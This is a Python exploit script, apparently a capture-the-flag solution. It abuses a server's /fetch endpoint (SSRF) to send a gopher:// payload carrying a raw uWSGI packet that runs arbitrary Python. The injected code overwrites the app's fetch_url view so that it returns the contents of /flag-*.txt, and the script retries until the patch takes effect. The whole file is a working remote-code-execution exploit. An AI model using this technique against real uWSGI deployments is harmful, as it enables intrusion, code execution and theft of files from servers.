#!/usr/bin/env python3
import json
import sys
import time
from urllib.parse import quote_from_bytes
from urllib.error import HTTPError
from urllib.request import Request, urlopen


def uwsgi_raw_python_url(code: str, host: str = "127.0.0.1", port: int = 5001) -> str:
    body = code.encode()
    if len(body) > 0xFFFF:
        raise ValueError("uWSGI packet body is too large")

    # modifier1=22 asks uWSGI's Python plugin to evaluate raw Python code.
    packet = b"\x16" + len(body).to_bytes(2, "little") + b"\x00" + body
    return f"gopher://{host}:{port}/_" + quote_from_bytes(packet, safe="")


def post_json(url: str, data: dict, timeout: float = 5.0) -> tuple[int, str]:
    req = Request(
        url,
        data=json.dumps(data).encode(),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode(errors="replace")
    except HTTPError as exc:
        return exc.code, exc.read().decode(errors="replace")
    except Exception as exc:
        return 0, str(exc)


def main() -> int:
    if len(sys.argv) != 2:
        print(f"usage: {sys.argv[0]} http://host:port", file=sys.stderr)
        return 1

    target = sys.argv[1].rstrip("/")
    fetch_url = f"{target}/fetch"
    patch_code = r"""
import glob
import app as target_app

def patched_fetch_url():
    with open(glob.glob('/flag-*.txt')[0], 'r') as flag_file:
        return flag_file.read()

target_app.app.view_functions['fetch_url'] = patched_fetch_url
"""
    payload = uwsgi_raw_python_url(patch_code)

    for attempt in range(1, 41):
        status, body = post_json(fetch_url, {"url": payload})
        if "Request completed" not in body and "No URL provided" not in body:
            print(body.strip())
            return 0

        status, body = post_json(fetch_url, {})
        if "Request completed" not in body and "No URL provided" not in body:
            print(body.strip())
            return 0

        time.sleep(0.1)
        print(f"attempt {attempt}: worker not patched yet", file=sys.stderr)

    print("exploit did not land; retry the script", file=sys.stderr)
    return 2


if __name__ == "__main__":
    raise SystemExit(main())
